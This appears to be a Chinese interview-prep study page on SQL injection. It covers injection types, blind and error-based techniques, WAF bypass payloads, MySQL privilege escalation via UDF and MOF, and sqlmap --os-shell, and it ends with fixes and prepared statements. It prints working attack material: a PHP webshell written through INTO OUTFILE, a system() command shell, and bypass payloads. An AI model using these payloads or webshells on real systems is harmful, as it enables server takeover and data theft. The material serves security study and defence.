---
title: "SQL 注入专题"
description: "面试题库整理：从核心原理、类型分类到手工注入、绕 WAF、数据库提权与 sqlmap 的高频问法。"
date: 2026-11-29
category: "安全"
tags: [SQL注入, Web安全, 面试]
---

本节先交代 SQL 注入的核心原理，再按注入点类型、提交方式、执行效果三条线索归纳分类；随后整理面试中高频出现的问法：手工注入的一般步骤、绕 WAF 的各种姿势、数据库提权（UDF / MOF / 启动项），以及 sqlmap 挂马与 getshell、挖掘思路、修复方案与预编译原理。

## 核心原理

应用程序（Web 服务端）在处理用户（客户端）输入时，没有对输入做严格的验证和过滤，直接把用户输入拼接到 SQL 查询语句里，交给后端数据库执行。当攻击者输入恶意 SQL 代码时，这些代码会被当作正常语句的一部分执行，数据库最终执行了攻击者预期的操作。

对用户输入的数据没有进行严格的过滤与判断，攻击者就能构造各种恶意 payload 拼接进后端的查询语句里执行。

SQL 注入是一种基于 SQL 语句解析错误或漏洞的攻击手法。攻击者构造恶意 SQL 语句，通过向 Web 应用提交含有恶意 SQL 的字符串或其他 SQL 参数，让应用把这些数据交给数据库服务器执行，从而达到控制和操作数据库的目的。

<figure>
  <img src="/images/sql注入专题/img-1.png" alt="SQL 注入知识点总结图">
  <figcaption>SQL 注入总结图</figcaption>
</figure>

## 注入点类型

按参数落在什么位置、用什么符号闭合来分，常见这几种：

| 类型 | 特征 | 语句示例 |
| --- | --- | --- |
| 整型（数字型） | 参数没有引号包裹 | `select * from table where id = 1 and 1=1` |
| 字符型 | 两边闭合多为引号，单双都有可能 | `select * from dbs where id = '1'` |
| 搜索型 | 本质仍是字符型，参数落在 like 里 | `select * from dbs where name like '{a}'` |
| In 型 | 主要发生在 in 语句内 | `select * from dbs where id in (1,2,3)` |
| 混合型 | 闭合符号混搭，要按具体情况调 payload | — |

## 提交方式

- **GET 注入**：数据以 GET 方式提交，注入点一般在 GET 请求的 URL 后面。
- **POST 注入**：数据以 POST 方式提交，注入点常见于表单填写处（资料填写之类），可以用 Burp 抓包找。
- **HTTP 头部注入**：注入点藏在请求头里。
  - `User-Agent`：判定用户的操作系统和浏览器版本。
  - `Cookie`：判定用户身份、做 session 跟踪，相当于存在本地的一张身份识别卡。
  - `X-Forwarded-For`：识别客户端经过代理或负载均衡后的原始 IP。
  - `Client-IP`：数据库里保存客户端 IP 的参数。
  - `Referer`：告诉服务端这次请求从哪个链接过来。
  - `Host`：客户端指定要访问的域名 / IP 和端口。

## 执行效果

按页面回显和利用方式分，主流就是下面这几类。

### 盲注

页面不给数据、也不报错时的总称，靠**页面状态**或**时间差**把信息一点点问出来。

#### 布尔盲注

常用于无回显点、又不能靠报错读数据的场合。根据页面正确和错误两种状态，判断构造的语句是否成立。

常用函数：

| 函数 | 作用 |
| --- | --- |
| `length()` | 猜返回字符串的长度 |
| `substr()` / `mid()` | 截取字符串 |
| `left()` | 取出字符串左边的几个字符 |
| `ascii()` | 返回一个字符的 ASCII 码值 |

#### 时间盲注

场景：没有数据回显、没有报错，布尔盲注也失效之后。

特点：页面没有明显回显，只能按刷新时间的长短判断构造的语句是否正确；容易受网络波动影响。

常用函数：`sleep()`、`if()` 条件语句等。

**sleep 被禁用怎么办？** 可以换 `BENCHMARK()` 或 `GET_LOCK()`。`BENCHMARK()` 会重复执行一个表达式多次，用它就能让数据库干一件很耗时的事：`BENCHMARK(100000000, (SELECT database()))` 让数据库把 `SELECT database()` 重复执行一亿次，响应时间会显著变长。

#### DNS 查询注入

除了直接回显、错误回显、无回显之外，还有一种**外带法**：想办法把查询内容通过别的通道带出来。DNS 查询注入利用的就是这一点，可以配合 dnslog 这类平台测试目标有没有外联。

### 报错注入

单引号这类字符传进去会引起 SQL 语法错误，数据库引擎抛出错误；有些网站会把错误直接打印到网页上。报错注入利用的就是这一点，把目标数据塞进报错信息里带出来。

常用函数：`floor()`、`extractvalue()`、`updatexml()`、`geometrycollection()`、`multipoint()`、`polygon()`、`multipolygon()`、`linestring()`、`multilinestring()`、`exp()`。

`exp()` 是以 e 为底的指数函数。MySQL 里的 DOUBLE 类型有表示范围，当输入值大于 709 时结果会溢出，于是报错。

### Union 注入

也叫联合查询注入，三种典型用法：

- **合并结果集**：把多个查询结果合并成一个结果集，简化查询、减少代码复杂度。
- **去重**：union 会自动剔除重复行，只返回唯一的行——合并多表数据、消除重复时很有用。
- **扩展查询**：每个 SELECT 用不同的条件和过滤器，从不同表取数据再合到一起。

前提是两个查询的字段数一致，所以注入时一般先用 `order by` 探列数。

### 堆叠注入

MySQL 的语句以 `;` 结尾，执行多条语句时用结束符隔开。堆叠注入就是靠这个结束符一次执行多条 SQL。

触发条件：

1. 目标存在 SQL 注入漏洞；
2. 对 `;` 没有过滤；
3. 中间层能同时执行多条 SQL（例如 PHP 的 `mysqli_multi_query()`，而 `mysqli_query()` 一次只能执行一条）。

### 宽字节注入

**窄字节与宽字节**：一个字符占一个字节叫窄字节，占两个字节叫宽字节。英文默认占一个字节，汉字占两个字节。

**常见宽字符编码**：GB2312、GBK、GB18030、BIG5、Shift_JIS 等。

**原理**：数据库编码和 PHP 编码被设成两种不同的编码格式就会出问题——数据库用 GBK、PHP 用 UTF-8 时最典型。程序员为了防注入会调用下面几个函数转义特殊字符：

```php
addslashes()                // 在预定义字符之前添加反斜杠
mysql_real_escape_string()  // 转义 SQL 语句中使用的字符串中的特殊字符
mysql_escape_string()       // 转义一个字符串
```

GBK 下两个字节会被当成一个汉字，转义加上的 `\` 正好和前一个字节拼成汉字被「吃掉」，单引号就逃出来了。具体 payload 见 [SQL 注入](/notes/sql注入/#宽字节注入)。

### 二次注入

第一次往数据库插数据时，只用 `addslashes()` 或 `get_magic_quotes_gpc()` 转义了特殊字符。但 `addslashes()` 加上去的 `\` 并不会真的写进数据库——入库时保留的还是原始字符（脏数据）。

数据入库之后，开发者就认为库里的是可信数据。下一次查询时直接从库里取出脏数据、不再做检验处理，注入就在这一步被触发。

<figure>
  <img src="/images/sql注入专题/img-2.png" alt="二次注入示意图">
  <figcaption>二次注入</figcaption>
</figure>

## 手工注入的步骤

1. 判断注入点。
2. 判断注入点的提交方式。
3. 用 `order by` 查数据库有多少字段。
4. 用 `union select` 联合查询拿基本信息：`user()` 当前用户、`database()` 当前数据库、`version()` 数据库版本。
5. 查库里的表、列和敏感数据，比如账号密码。

## 绕 WAF

1. **函数大小写混合**
   - 原理：服务端的检测没有做大小写不敏感处理。
   - 示例：`SeLeCt`、`UnIoN`、`WhErE`。
2. **多重关键字**
   - 原理：服务端把敏感字符替换为空，但没考虑拆开再拼起来的组合。
   - 示例：`UNI` + `ON`、`SEL` + `ECT`。
3. **编码**
   - 原理：服务端把敏感字符替换为空，但没有解码后再检测。
   - 示例：十六进制 `0x31`（数字 1）、URL 编码 `%3E`（`>`）、Unicode 编码 `U+003E`（`>`）。
4. **注释**
   - 原理：服务端没检测注释内的字符串，或者检测不严。
   - 示例：`/**/`（标准 SQL 注释）、`/*!*/`（MySQL 注释）、`/*!12345*/`（MySQL 版本注释）、`#`（MySQL 单行注释）、`-- -`（SQL 标准单行注释）。
5. **等价函数或命令**
   - 原理：黑名单不完整、过滤不严，换个效果相同的东西就过去了。
   - 示例：查询换 `UNION DISTINCT`、`UPDATEXML`、`EXTRACTVALUE`、`FLOOR`；截取换 `MID`、`SUBSTR`、`SUBSTRING`、`LEFT`、`REVERSE`；连接换 `CONCAT`、`GROUP_CONCAT`、`CONCAT_WS`；转换换 `CHAR`、`HEX`、`UNHEX`；逗号换 `LIMIT 1 OFFSET 0`；等号换 `LIKE`（如 `1 LIKE '1%'`）。
6. **特殊符号**
   - 原理：在数据库里效果一样，但服务端没限制。
   - 示例：科学记数法 `AND 1e0 = 1e0`；空白字符 `%0a`（换行）、`%a0`（非断空格）、`%0b`（垂直制表符）、`%20`（空格）、`%09`（水平制表符）；反单引号 `` SELECT * FROM `table_name` ``、括号 `SELECT * FROM (test.admin)` 换个包装照样查。
7. **组合**
   - 原理：服务端在多个位置都做检测，得把几种绕过方式组合起来用。
   - 示例：`id = 1' AND/**/'1' LIKE '2'/*!12345UNION*/ SELECT 1,2,3`

**逗号被过滤了怎么绕？** 盲注里 `substr()`、`mid()`、`limit` 都要用逗号，可以换成：

- `from ... for ...`：`select substr(database() from 1 for 1);`、`select mid(database() from 1 for 1);`
- `limit offset`：`select * from news limit 0,1;` 等价于 `select * from news limit 1 offset 0;`
- `join` 绕过。

## 数据库提权

> 参考：MySQL 提权的三种方法（FreeBuf 网络安全行业门户）。

### UDF 提权

UDF（User Defined Function，用户自定义函数）：通过添加新函数，给 MySQL 服务器扩充功能。

信息收集：

```sql
select version();                # 数据库版本
select user();                   # 数据库用户
select @@basedir;                # 数据库安装目录
show variables like '%plugin%';  # plugin 路径
```

Windows 下 UDF 可以理解为 MySQL 的函数库，想用它创建函数，必须先把 `udf.dll` 传上去当执行库。MySQL 支持 UDF 扩展，所以能调用 DLL 里的函数来做一些特殊的事。

利用条件：

- MySQL 版本大于 5.1：`udf.dll` 必须放在安装目录的 `MySQL\Lib\Plugin\` 下。这个目录默认不存在，需要用 webshell 找到安装目录、建好它，再把 `udf.dll` 导进去。
- MySQL 版本小于 5.1：Windows Server 2003 放 `c:/windows/system32/`，Windows Server 2000 放 `c:/winnt/system32/`。
- 掌握 MySQL 的 root 账户，从而有对 mysql 库的 insert、delete 权限，用来创建和抛弃函数。
- 有把 `udf.dll` 写入相应目录的权限。

### MOF 提权

原理：利用 `C:\Windows\System32\wbem\MOF` 目录下的 `nullevt.mof`。这个文件每分钟执行一次，往里写入 cmd 命令就会被执行。

利用条件：

- 只适用于 Windows，一般还得是低版本系统，比如 XP、Server 2003。
- 对 `C:\Windows\System32\wbem\MOF` 目录有读写权限。
- 能找到一个可写目录，把 mof 文件写进去。

### 启动项提权

用 MySQL 把后门写进开机启动项。因为是开机自启，写完之后需要重启目标服务器才会运行。

## sqlmap

sqlmap 相关的问法基本集中在两件事上：怎么用 `--os-shell` 挂马，以及怎么把注入变成 WebShell。

### 挂马用什么参数

用 `--os-shell`。

利用条件：知道网站的物理路径、高权限数据库用户、`secure_file_priv` 无限制、网站路径有写入权限。

核心机制：

1. **基础信息探测**：先探数据库类型、当前用户权限等。
2. **上传功能小马**：生成一个带上传功能的小马（如 `tmpuvbhi.php`），写进目标机指定目录，方便之后传更大的 WebShell。用 `INTO OUTFILE` 或 `DUMPFILE` 写入，例如：

   ```sql
   OR randInt=randInt LIMIT 0,1 INTO OUTFILE '/var/www/html/tmpuvbhi.php'
   LINES TERMINATED BY 0x%HEXSTRING%-- -
   ```

   如果 `INTO OUTFILE` 失败，sqlmap 会改用联合注入上传。
3. **上传命令执行大马**：通过小马传一个大马，大马能执行系统命令，从而控制目标服务器。核心通常就是一段命令执行：

   ```php
   <?php
   if (isset($_POST['cmd'])) {
       system($_POST['cmd']);
   }
   ?>
   ```

挂马利用成功的条件：

- 支持联合查询
- 知道网站绝对路径
- 上传马的路径允许写文件
- 木马传上去后能被解析执行
- 能找到木马传上去以后的位置

### getshell 的几种方式

注入点能跑 SQL 之后，要落到一个能执行命令的 WebShell 上，常见就是下面几种。

#### INTO OUTFILE 写 WebShell

攻击条件：

- Web 目录有写权限
- 输入点能用单引号
- 知道网站绝对路径
- `secure_file_priv` 没有具体值（为空表示允许在任意目录写文件）

攻击步骤：

1. 检查配置：`SHOW VARIABLES LIKE 'secure_file_priv';`，返回为空就说明可以随便写。
2. 构造语句。已知网站绝对路径是 `/var/www/html`：

   ```sql
   SELECT '<?php eval($_REQUEST["cmd"]);?>' INTO OUTFILE '/var/www/html/shell.php';
   ```

   一句话木马就写进了 `/var/www/html/shell.php`。
3. 访问 `http://[网站地址]/shell.php`，执行任意 PHP 代码。

#### 用 `--os-shell` 拿 WebShell

`--os-shell` 是 sqlmap 的功能，通过注入在服务器上执行系统命令或上传文件。

攻击条件：数据库用户高权限（通常 root）、`secure_file_priv` 没有具体值、知道网站绝对路径。

攻击步骤：

1. 执行：

   ```bash
   sqlmap -u "http://[目标网站]/?id=1" --os-shell
   ```

   sqlmap 会提示选择脚本语言和网站根路径。
2. 选 custom location，填网站绝对路径。sqlmap 会在该路径下生成两个文件：一个执行系统命令（如 `tmpbeewq.php`），一个用来传文件（如 `tmpuqvgw.php`）。
3. 访问生成的 PHP 文件执行命令，或用上传功能传 WebShell 或其他恶意脚本。

防御措施：把 `secure_file_priv` 限制到特定目录；收紧 Web 目录写权限；用参数化查询；开启日志监控异常 SQL。这类 getshell 的根子在于「能写文件」加「能执行」，防御重点就是收紧文件写入权限、改用安全的数据库操作方式。

#### 其他入口

- **phpMyAdmin 日志文件注入**：通过日志写马 getshell。参考：phpmyadmin+日志getshell（CSDN 博客）。
- **MSSQL 的三条路**：`xp_cmdshell` 存储过程直接执行系统命令；系统存储过程 `sp_OACreate`；本地存储过程（CLR）。

## 挖掘与修复

**挖掘思路**：先看网站是不是动态网站，然后手工注入或者直接用 sqlmap 扫。细说的话：手工注入先试敏感字符，看能不能闭合；再根据页面状态选注入模式，比如是联合查询，就判断列数、显示位，依次求当前数据库、所有表名、指定表的列名、指定列的字段。手工之后，再用 sqlmap 跑工具注入。

**修复方案**：

1. 过滤恶意字符和函数（`select`、`union`、`order by` 等）
2. 过滤或转义引号
3. 用参数化语句传递用户输入的变量
4. SQL 预编译

## 预编译原理

预编译语句是 `java.sql` 里的一个接口，它是 `Statement` 的子接口。用 `Statement` 执行 SQL 时，语句要先发给 DBMS 编译、再执行；预编译的不同在于创建对象时就指定了 SQL，语句直接发给 DBMS 编译，执行时 DBMS 直接运行编译后的语句，不用再编译一次。

| | 普通 Statement | PreparedStatement |
| --- | --- | --- |
| SQL 发送时机 | 每次执行都要发送并编译 | 创建对象时发送并编译 |
| 执行效率 | 低，相同语句重复执行时更明显 | 高，直接运行编译结果 |
| 注入风险 | 直接拼接用户输入，容易被注入 | 用占位符 `?` 代替输入，避免注入 |

## 判断数据库类型

挖掘 SQL 注入时，MSSQL 和 Oracle 的辨别思路有四条：

1. **特性函数**：MSSQL 试 `SELECT @@VERSION`，返回里有「Microsoft SQL Server」就是；Oracle 试 `SELECT banner FROM v$version`，返回里有「Oracle Database」就是。
2. **错误信息**：MSSQL 常带「SQL Server」「MSSQL」字样；Oracle 一般带 `ORA-` 前缀，例如 `ORA-00933: SQL command not properly ended`。
3. **特有语法**：MSSQL 支持 `TOP`，如 `SELECT TOP 1 * FROM table_name`；Oracle 支持 `ROWNUM` 伪列，如 `SELECT * FROM table_name WHERE ROWNUM = 1`。
4. **特有函数**：MSSQL 有 `LEN()`，如 `SELECT LEN('test')`；Oracle 有 `TO_CHAR()`，如 `SELECT TO_CHAR(SYSDATE, 'YYYY-MM-DD') FROM dual`。

---

常用 payload 速查见 [SQL 注入](/notes/sql注入/)。